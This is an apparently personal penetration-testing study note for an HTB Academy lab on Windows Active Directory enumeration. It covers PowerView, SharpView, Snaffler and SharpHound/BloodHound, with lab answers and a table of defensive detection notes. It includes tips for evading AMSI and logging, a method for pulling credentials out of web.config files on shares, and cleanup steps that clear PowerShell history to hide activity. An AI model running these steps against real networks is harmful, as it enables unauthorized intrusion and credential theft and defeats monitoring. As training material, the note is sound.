# Credentialed Enumeration — Windows Active Directory Reconnaissance
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ AD_HUB]]

> [!TLDR]
> **WHEN:** You have gained valid domain credentials and are operating from a Windows attack host, requiring deep, native integration with Active Directory for comprehensive reconnaissance.
>
> **FLOW:** LOAD MODULES → ENUMERATE OBJECTS (Users/Groups/Trusts) → HUNT SENSITIVE FILES → MAP ATTACK PATHS (BloodHound) → PLAN ESCALATION
>
> **PRIMARY CHECKS:** `Get-ADDomain` → `Get-DomainUser -SPN` → `Snaffler.exe` → `SharpHound.exe`
>
> **GOAL:** Leverage native Windows tools and specialized AD frameworks to map the entire domain landscape, identify high-value targets, discover sensitive data, and visualize privilege escalation paths while blending in with legitimate administrative activity.

---

## 🎯 OBJECTIVE

Execute comprehensive Active Directory enumeration from a Windows environment using native PowerShell modules and specialized offensive frameworks. This approach provides deeper attribute analysis, stealthier execution, and advanced attack path visualization compared to Linux-based alternatives, enabling precise targeting for lateral movement and privilege escalation.

---

# 🔎 01 — DISCOVERY

## Automated

```powershell
# 1. Automated Sensitive File Discovery (Snaffler)
.\Snaffler.exe -s -d inlanefreight.local -o snaffler.log -v data

# 2. Comprehensive Attack Path Data Collection (SharpHound)
.\SharpHound.exe -c All --zipfilename ILFREIGHT
```

## Manual

### Native Module & Framework Loading
```powershell
# Load native Active Directory module (if RSAT is installed)
Import-Module ActiveDirectory
Get-Module | Where-Object {$_.Name -eq "ActiveDirectory"}

# Load PowerView for advanced reconnaissance
Import-Module .\PowerView.ps1
```

> [!CHECK]  
> **Tool Selection Criteria:**
> - **ActiveDirectory Module:** Best for stealth; blends perfectly with legitimate admin tasks.
> - **PowerView:** Best for deep, recursive relationship analysis and custom LDAP filtering.
> - **SharpView:** Best for environments with PowerShell Constrained Language Mode (CLM) or heavy AMSI monitoring.
> - **Snaffler:** Best for automated, regex-based hunting of credentials/configs across all accessible shares.
> - **BloodHound:** Best for visualizing complex, multi-hop privilege escalation paths.

---

# 🧭 02 — DECISION TREE

```text
                     VALID DOMAIN CREDENTIALS (Windows Host)
                          │
                          ▼
                 Is RSAT / ActiveDirectory Module available?
                    │           │
                   YES          NO
                    │           │
                    ▼           ▼
              Use Native     Load PowerView / 
              Get-AD* Cmdlets SharpView
                    │                 │
                    └────────┬────────┘
                             ▼
                 Need to find sensitive files/configs?
                    │           │
                   YES          NO
                    │           │
                    ▼           ▼
              Run Snaffler   Map Attack Paths
              (-v data)      with SharpHound
                    │                 │
                    └────────┬────────┘
                             ▼
                 Analyze BloodHound GUI for:
                 - Kerberoastable users
                 - Unconstrained/Constrained Delegation
                 - Shortest path to Domain Admins
                             │
                             ▼
                 Execute Targeted Exploitation
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — Native ActiveDirectory Module

> [!WHEN]  
> You are on a domain-joined admin workstation or server with RSAT installed, and maximum stealth is required.

### EXPLOIT
```powershell
# Get comprehensive domain information (including child domains)
Get-ADDomain

# Find Kerberoastable users (accounts with SPNs)
Get-ADUser -Filter {ServicePrincipalName -ne "$null"} -Properties ServicePrincipalName

# Enumerate all domain trusts
Get-ADTrust -Filter *

# Get detailed group membership (including nested)
Get-ADGroupMember -Identity "Backup Operators" -Recursive
```

---

## Attack Vector 2 — PowerView Deep Reconnaissance

> [!WHEN]  
> You need advanced LDAP querying capabilities, recursive group analysis, or cross-domain trust mapping that native cmdlets handle poorly.

### EXPLOIT
```powershell
# Get detailed user analysis (admincount, SPN, last logon)
Get-DomainUser -Identity mmorgan -Domain inlanefreight.local | Select-Object name,samaccountname,admincount,useraccountcontrol

# Map all domain trusts (identifies WITHIN_FOREST vs FOREST_TRANSITIVE)
Get-DomainTrustMapping

# Test if current user has local admin rights on a specific host
Test-AdminAccess -ComputerName ACADEMY-EA-MS01

# Find all hosts where the current user has local admin access
Find-LocalAdminAccess
```

---

## Attack Vector 3 — SharpView (Evasion)

> [!WHEN]  
> PowerShell is heavily monitored (Script Block Logging, AMSI) or restricted (Constrained Language Mode), requiring a .NET binary alternative.

### EXPLOIT
```cmd
# Enumerate specific user via SharpView (bypasses PowerShell logging)
.\SharpView.exe Get-DomainUser -Identity forend

# Get help for specific SharpView functions
.\SharpView.exe Get-DomainUser -Help
```

---

## Attack Vector 4 — Snaffler (Sensitive File Hunting)

> [!WHEN]  
> You need to automatically crawl all accessible network shares to find configuration files, databases, or credentials without manual browsing.

### EXPLOIT
```cmd
# Execute Snaffler with console output and log file
.\Snaffler.exe -s -d inlanefreight.local -o snaffler.log -v data

# Analyze output for High-Risk (Red) files:
# .key, .config, .sqldump, .kdb (KeePass), .ppk (PuTTY)
```

---

## Attack Vector 5 — BloodHound (Attack Path Visualization)

> [!WHEN]  
> You need to identify complex, multi-hop privilege escalation paths (e.g., User A is in Group B, which has GenericAll over Computer C).

### EXPLOIT
```cmd
# 1. Collect all data (Group, LocalAdmin, Session, Trusts, ACL, etc.)
.\SharpHound.exe -c All --zipfilename ILFREIGHT

# 2. Upload ZIP to BloodHound GUI (neo4j / HTB_@cademy_stdnt!)

# 3. Execute High-Impact Cypher Queries:
# Find all Kerberoastable users:
MATCH (u:User) WHERE u.hasspn=true RETURN u

# Find shortest path to Domain Admins:
MATCH (m:User) WHERE NOT m.name = "ANONYMOUS LOGON" AND NOT m.name ENDS WITH "$" 
MATCH (n:Group) WHERE n.name = "DOMAIN ADMINS@INLANEFREIGHT.LOCAL" 
MATCH p = shortestPath((m)-[*1..]->(n)) RETURN p

# Find users with DCSync rights:
MATCH p=()-[:DCSync|AllExtendedRights|GenericAll]->(:Domain) RETURN p
```

---

# 🧪 04 — VERIFICATION (HTB Academy Lab Context)

### Lab Question 1: "Using Bloodhound, determine how many Kerberoastable accounts exist within the INLANEFREIGHT domain."
```cypher
// BloodHound Raw Query
MATCH (u:User) WHERE u.hasspn=true RETURN count(u)
```
> [!SUCCESS]  
> **Answer:** `[number]` (e.g., `13`)

### Lab Question 2: "What PowerView function allows us to test if a user has administrative access to a local or remote host?"
```powershell
Get-Help Test-AdminAccess
```
> [!SUCCESS]  
> **Answer:** `Test-AdminAccess`

### Lab Question 3 & 4: "Run Snaffler and hunt for a readable web config file. What is the name of the user in the connection string within the file? What is the password?"
```cmd
# 1. Find web.config files
.\Snaffler.exe -d INLANEFREIGHT.LOCAL -s -v data | findstr -i "web.config"

# 2. Read the identified file
type "\\HOSTNAME\Share\path\web.config"

# 3. Extract credentials from:
# connectionString="Server=...;User ID=USERNAME;Password=PASSWORD_HERE;"
```
> [!SUCCESS]  
> **Answer 3:** `[username]` (e.g., `sqlservice`)  
> **Answer 4:** `[password]` (e.g., `MyV3ryStr0ngP@ssw0rd!`)

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> Windows-based enumeration generates significant Event ID 4662 (Directory Service Access) and 4688 (Process Creation) logs. Clean up all artifacts to maintain operational security.

### Cleanup Procedures
```powershell
# 1. Remove downloaded tools (PowerView, SharpView, Snaffler, SharpHound)
Remove-Item C:\Tools\PowerView.ps1, C:\Tools\Snaffler.exe, C:\Tools\SharpHound.exe -Force -ErrorAction SilentlyContinue

# 2. Delete generated output files and ZIP archives
Remove-Item C:\Tools\*.zip, C:\Tools\snaffler.log -Force -ErrorAction SilentlyContinue

# 3. Clear PowerShell command history
Remove-Item $env:APPDATA\Microsoft\Windows\PowerShell\PSReadline\ConsoleHost_history.txt -ErrorAction SilentlyContinue
Clear-History
```

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
WINDOWS CREDENTIALED ENUMERATION WORKFLOW
│
├── 1. INITIAL RECON
│    ├── Get-ADDomain (Map domain/child domains)
│    └── Get-ADTrust (Identify trust relationships)
│
├── 2. DEEP OBJECT ENUMERATION
│    ├── Get-DomainUser -SPN (Kerberoasting targets)
│    └── Get-DomainGroupMember -Recurse (Nested privileges)
│
├── 3. FILE & ACCESS HUNTING
│    ├── Snaffler (Automated sensitive file discovery)
│    └── Find-LocalAdminAccess / Test-AdminAccess
│
├── 4. ATTACK PATH VISUALIZATION
│    ├── SharpHound -c All
│    └── BloodHound GUI (Shortest path to DA, DCSync rights)
│
└── 5. CLEANUP
     └── Delete tools/logs → Clear PS history
```

---

# ⚡ 07 — QUICK REFERENCE

| Goal | Command / Syntax |
|---|---|
| **Load AD Module** | `Import-Module ActiveDirectory` |
| **Get Domain Info** | `Get-ADDomain` |
| **Find Kerberoastable** | `Get-ADUser -Filter {ServicePrincipalName -ne "$null"}` |
| **PowerView User Info** | `Get-DomainUser -Identity forend \| Select name,admincount,useraccountcontrol` |
| **Map Trusts** | `Get-DomainTrustMapping` |
| **Test Local Admin** | `Test-AdminAccess -ComputerName <hostname>` |
| **SharpView Enum** | `.\SharpView.exe Get-DomainUser -Identity forend` |
| **Snaffler Hunt** | `.\Snaffler.exe -s -d inlanefreight.local -o snaffler.log -v data` |
| **SharpHound Collect**| `.\SharpHound.exe -c All --zipfilename <name>` |
| **BloodHound DA Path**| `MATCH p=shortestPath((m:User)-[*1..]->(n:Group {name:"DOMAIN ADMINS@..."})) RETURN p` |

---

# 🛡️ 08 — DEFENSIVE NOTES

| Attack Vector | Detection Signature (Event IDs) | Mitigation |
|---|---|---|
| **PowerView / SharpHound** | Massive spike in Event ID 4662 (Directory Service Access) querying users, groups, computers, and ACLs from a non-DC host. | Restrict LDAP read permissions for standard domain users. Monitor for bulk LDAP enumeration patterns. |
| **Snaffler Execution** | Event ID 4688 (Process Creation) for `Snaffler.exe` followed by rapid Event ID 5140 (Share Access) across multiple hosts. | Monitor for unauthorized file sharing enumeration tools. Restrict standard users from accessing sensitive shares. |
| **Native AD Module Abuse** | Event ID 4688 for `powershell.exe` loading `ActiveDirectory` module by non-IT personnel. | Implement Just-In-Time (JIT) access. Restrict RSAT installation to dedicated Privileged Access Workstations (PAWs). |
| **SharpView Execution** | Event ID 4688 for `SharpView.exe` or AMSI alerts on .NET assembly loading. | Deploy AppLocker/WDAC to restrict execution of unauthorized .NET binaries. Enable AMSI for all PowerShell/.NET activity. |

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **The vulnerability is not "the tools are powerful."**
> 
> The vulnerability is **the default Active Directory configuration that allows *any* authenticated domain user to read the vast majority of AD objects, combined with the human tendency to store sensitive credentials in accessible network shares.**

> [!TLDR]  
> **1. Load native modules (stealth) → 2. Enumerate users/trusts (PowerView) → 3. Hunt files (Snaffler) → 4. Map paths (BloodHound) → 5. Clean up artifacts.**

> [!WARNING]  
> **BloodHound data collection is extremely noisy.** Running `SharpHound.exe -c All` generates thousands of LDAP queries in seconds, which is a primary trigger for SOC alerts. Always perform comprehensive BloodHound collection during approved testing windows, or use the `--stealth` flag to reduce the footprint. Balance the need for comprehensive data with operational security. Always clean up tools and logs post-engagement.

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ AD_HUB]]  ·  Manual home → [[README]]

